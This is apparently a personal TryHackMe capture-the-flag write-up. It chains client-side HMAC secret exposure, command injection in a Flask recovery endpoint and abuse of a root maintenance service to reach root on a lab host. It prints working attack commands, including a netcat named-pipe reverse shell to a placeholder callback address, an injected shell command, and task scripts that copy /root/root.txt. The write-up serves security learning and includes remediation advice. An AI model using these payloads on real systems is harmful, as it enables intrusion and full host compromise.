# TryHackMe — Sidequests 2026: SQ1 The Unwinnable Game

> **Status:** Completed  
> **Objectives:** 5/5  
> **Initial access:** Web application command injection  
> **Privilege escalation:** Weak credential derivation and abuse of a root maintenance service  
> **Final privilege:** Root  
> **Environment:** Kali Linux / TryHackMe lab

## 1. Overview

This challenge involved compromising a vulnerable web application and escalating privileges on its Linux host.

The investigation covered:

- Network reconnaissance and service enumeration
- Client-side secret exposure and HMAC forgery
- OS command injection
- Reverse shell establishment
- Linux user and file enumeration
- Deterministic password generation
- Privileged service abuse
- Root access and flag retrieval

All testing was performed against the designated TryHackMe lab target.

**Note:** Challenge flags, target addresses, and local callback addresses have been redacted from this public report.

---

## 2. Initial reconnaissance

### 2.1 Port scanning

I started by identifying the services exposed by the target.

```bash
nmap -p- -sC -sV --min-rate 10000 -A <TARGET_IP> -Pn -oN scan.txt
```

The scan identified two open ports:

| Port | Service | Details |
|---|---|---|
| 22 | SSH | OpenSSH 9.6p1 |
| 31337 | HTTP | Werkzeug 3.1.9 / Python 3.12.3 |

The web application on port `31337` became the primary focus.

### 2.2 Web application inspection

I opened the application in a browser:

```text
http://<TARGET_IP>:31337/
```

The website presented a game and a prize vault. The objective was to claim a prize that appeared impossible to win.

I inspected the JavaScript files loaded by the page, particularly:

```text
/static/game.js
/static/sha256.js
```

---

## 3. Vulnerability 1 — Client-side HMAC secret exposure

### 3.1 Discovery

Inspection of `game.js` revealed that the HMAC signing secret was embedded in the client-side JavaScript.

This was a serious design weakness: browser-delivered JavaScript is accessible to users, so a secret included in it cannot be treated as confidential.

The application used HMAC-SHA256 to verify submitted scores.

### 3.2 Understanding the signature

The server calculated the expected signature using the score and a secret:

```python
expected = hmac.new(
    SCORE_SECRET.encode(),
    str(score).encode(),
    hashlib.sha256
).hexdigest()
```

Because the secret was exposed, I could reproduce the signature locally.

### 3.3 Generating a valid signature

I used Python:

```python
import hmac
import hashlib

secret = b"<EXPOSED_CLIENT_SIDE_SECRET>"
score = 100

signature = hmac.new(
    secret,
    str(score).encode(),
    hashlib.sha256
).hexdigest()

print(signature)
```

I submitted the generated signature to the score endpoint:

```bash
curl -i -X POST http://<TARGET_IP>:31337/api/score \
  -H "Content-Type: application/json" \
  -d '{"score":100,"sig":"<GENERATED_SIGNATURE>"}'
```

The server accepted the score and returned a successful winning response.

### 3.4 Vault access

After winning the game, I accessed:

```text
http://<TARGET_IP>:31337/vault
```

This completed the first objective.

**Security lesson:** Never place authentication secrets in client-side code. Authorization and signature verification must rely on secrets protected on the server.

---

## 4. Vulnerability 2 — OS command injection

### 4.1 Inspecting the recovery feature

The vault included a file-recovery feature. I inspected its JavaScript and identified the endpoint:

```text
POST /api/recover
```

The request submitted a household name as form data.

### 4.2 Source-code discovery

Inspection of the Flask application's `app.py` revealed:

```python
household = request.form.get("household", "")

cmd = "/opt/cypher-stream/recover.sh " + household

out = subprocess.check_output(
    cmd,
    shell=True,
    stderr=subprocess.STDOUT,
    timeout=10
).decode(errors="replace")
```

The application concatenated user-controlled input into a shell command and executed it with `shell=True`.

This created an OS command injection vulnerability.

### 4.3 Confirming command execution

I appended a harmless command to the household parameter:

```text
creekside_inn; id
```

The response revealed that the command executed under the `relay` account:

```text
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

This confirmed arbitrary command execution.

### 4.4 Initial access

The target's application directory was:

```text
/home/relay/relay-app
```

I enumerated the account and identified the user flag:

```bash
whoami
id
pwd
hostname
cat /home/relay/user.txt
```

The user flag was successfully recovered.

**Security lesson:** Avoid building shell commands by concatenating user input. Prefer APIs that execute commands with argument arrays and validate each input against a strict allowlist.

---

## 5. Establishing an interactive reverse shell

Command injection provided command execution, but an interactive shell made local enumeration easier.

### 5.1 Start the listener

On Kali Linux, I started Penelope:

```bash
penelope
```

The listener used port `4444`.

### 5.2 Reverse shell

I used a named-pipe reverse shell payload through the vulnerable recovery parameter:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <KALI_IP> 4444 >/tmp/f
```

Penelope received the connection and identified the target as a Linux x86-64 host.

The interactive session was established as:

```text
relay@<TARGET_HOST>:~/relay-app$
```

The reverse shell provided a convenient environment for further enumeration.

---

## 6. Local enumeration — discovering the operator account

### 6.1 Inspecting the relay account

I inspected the home directory:

```bash
ls -la /home/relay
```

The directory contained:

```text
.bash_history
relay-app/
user.txt
venv/
```

### 6.2 Shell history discovery

I checked the shell history:

```bash
history
```

Several entries stood out:

```text
python3 keygen.py
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
```

This suggested that a previous user had generated a password, inspected an enumeration file, and switched to the `operator` account.

This was an important lead.

### 6.3 Inspecting the Cypher Stream directory

I navigated to:

```bash
cd /opt/cypher-stream
ls -la
```

The directory contained:

```text
flag_enum.txt
keygen.py
queue/
recover.sh
relay-maintenance-runner.py
```

The enumeration file contained the next challenge flag. It was recorded privately and redacted from this public report.

---

## 7. Credential discovery — recovering the operator password

### 7.1 Inspecting keygen.py

I inspected the password-generation script:

```bash
cat /opt/cypher-stream/keygen.py
```

The script used:

- The system hostname
- A hardcoded rotation salt
- SHA-256
- The first 16 hexadecimal characters of the resulting digest

The relevant algorithm was equivalent to:

```python
import hashlib
import socket

hostname = socket.gethostname()
salt = "<HARDCODED_ROTATION_SALT>"

digest = hashlib.sha256(
    (hostname + salt).encode()
).hexdigest()

print(digest[:16])
```

The password was deterministic. Anyone who knew the hostname and the hardcoded salt could regenerate it.

### 7.2 Generating the password

I executed the original script:

```bash
python3 /opt/cypher-stream/keygen.py
```

It returned the operator password.

I deliberately omit the generated password from this public report.

### 7.3 Switching to operator

I used:

```bash
su operator
```

After entering the generated password, the account switch succeeded.

I verified the new identity:

```bash
whoami
id
```

The result confirmed:

```text
uid=1002(operator) gid=37(operator) groups=37(operator)
```

### 7.4 Retrieving the operator flag

The operator home directory contained:

```text
README
maintenance/
operator.txt
```

I inspected the README and operator flag:

```bash
cat ~/README
cat ~/operator.txt
```

The README explained that the operator account could request privileged maintenance operations by placing files in the maintenance directory.

The operator flag was recovered and redacted from this report.

**Security lesson:** Passwords should not be derived from predictable machine information and hardcoded salts. Use cryptographically secure random credentials and an appropriate credential-management process.

---

## 8. Privilege escalation — abusing the root maintenance service

### 8.1 Inspecting the maintenance instructions

The operator README explained that tasks placed in:

```text
/home/operator/maintenance
```

would be picked up and executed by a maintenance process.

I checked the directory:

```bash
ls -ld ~/maintenance
ls -la ~/maintenance
```

The directory was owned by `operator`, with permissions allowing that account to create files.

### 8.2 Inspecting the maintenance runner

The root-owned runner was located at:

```text
/opt/cypher-stream/relay-maintenance-runner.py
```

Its important logic was:

```python
TASKS_DIR = "/home/operator/maintenance"
OPERATOR_UID = pwd.getpwnam("operator").pw_uid
```

It enumerated the maintenance directory, checked that each entry was a regular file, and checked that its owner was `operator`.

The critical execution operation was:

```python
subprocess.run(["/bin/bash", path], timeout=10)
```

This meant that scripts owned by `operator` were executed by Bash.

### 8.3 Confirming the systemd service identity

I inspected the service configuration:

```bash
cat /etc/systemd/system/relay-maintenance.service
```

The service contained:

```ini
[Service]
Type=simple
User=root
ExecStart=/usr/bin/python3 /opt/cypher-stream/relay-maintenance-runner.py
Restart=always
```

The critical setting was:

```ini
User=root
```

The maintenance runner therefore executed with root privileges.

The combination of a root-run service and an operator-writable task directory created a privilege-escalation vulnerability.

### 8.4 Verify root execution

Before accessing the root flag, I created a harmless diagnostic task:

```bash
cat > /home/operator/maintenance/verify.sh <<'EOF'
#!/bin/bash
id > /tmp/maintenance-proof.txt
EOF
```

The service picked up the file and executed it.

I checked the output:

```bash
cat /tmp/maintenance-proof.txt
```

The result confirmed:

```text
uid=0(root) gid=0(root) groups=0(root)
```

This verified root-level command execution through the maintenance service.

### 8.5 Retrieve the root flag

After confirming the execution identity, I created a task to read the root flag into a file accessible to the operator account:

```bash
cat > /home/operator/maintenance/get-root-flag.sh <<'EOF'
#!/bin/bash
cat /root/root.txt > /tmp/root-flag.txt
chmod 644 /tmp/root-flag.txt
EOF
```

After the maintenance service processed the task, I read the result:

```bash
cat /tmp/root-flag.txt
```

The final flag was successfully recovered and redacted from this public report.

**Security lesson:** A privileged automation service must not blindly execute scripts supplied by an unprivileged account. Restrict the available operations, validate task content, and use least privilege.

---

## 9. Complete attack chain

The compromise followed this sequence:

```text
Initial reconnaissance
        |
        v
Discover HTTP service
        |
        v
Inspect client-side JavaScript
        |
        v
Recover exposed HMAC secret
        |
        v
Forge winning score
        |
        v
Access prize vault
        |
        v
Discover command injection
        |
        v
Obtain reverse shell as relay
        |
        v
Enumerate local files and history
        |
        v
Discover deterministic password script
        |
        v
Recover operator credentials
        |
        v
Switch to operator
        |
        v
Discover root maintenance runner
        |
        v
Submit operator-owned maintenance task
        |
        v
Verify root execution
        |
        v
Retrieve final root flag
```

## 10. Tools used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning and service enumeration |
| Browser / curl | Web application inspection and HTTP requests |
| Python 3 | HMAC generation and script analysis |
| Kali Linux | Attacker environment |
| Penelope | Reverse shell listener and session management |
| Bash | Linux enumeration and maintenance task testing |
| SSH / `su` | Account and shell access |

## 11. Vulnerability summary and remediation

| Vulnerability | Impact | Recommended remediation |
|---|---|---|
| Client-side signing secret | Forged game scores | Keep secrets on the server |
| OS command injection | Command execution as `relay` | Avoid shell interpolation; use safe argument arrays |
| Predictable password derivation | Operator account compromise | Use randomly generated credentials |
| Hardcoded secret material | Credential recovery | Use secure secret management |
| Root service executes user-owned scripts | Root privilege escalation | Do not execute untrusted scripts as root |
| Excessive privilege in automation | Full host compromise | Apply least privilege and strict task allowlists |

## 12. Key takeaways

This challenge demonstrated how multiple weaknesses can be chained into a complete Linux host compromise.

The most important lessons I learned were:

1. Client-side code cannot protect server-side secrets.
2. Shell command construction must be handled carefully.
3. A reverse shell makes local enumeration and investigation easier.
4. Shell history, application source code, and configuration files can reveal important clues.
5. Predictable password-generation algorithms are not secure.
6. Systemd services running as root must be carefully designed.
7. A writable task directory becomes dangerous when a privileged service executes its contents without adequate restrictions.

The most significant lesson was that a service can be designed to help an unprivileged user perform maintenance, but if that service executes arbitrary user-supplied scripts as root, it effectively grants that user root-level command execution.

---

## 13. Completion

**Challenge:** SQ1 — The Unwinnable Game  
**Platform:** TryHackMe Sidequests 2026  
**Objectives:** 5/5  
**Initial account:** `relay`  
**Intermediate account:** `operator`  
**Final privilege:** `root`  

*This report documents my own practical investigation, the commands used, the vulnerabilities identified, and the security lessons learned.*

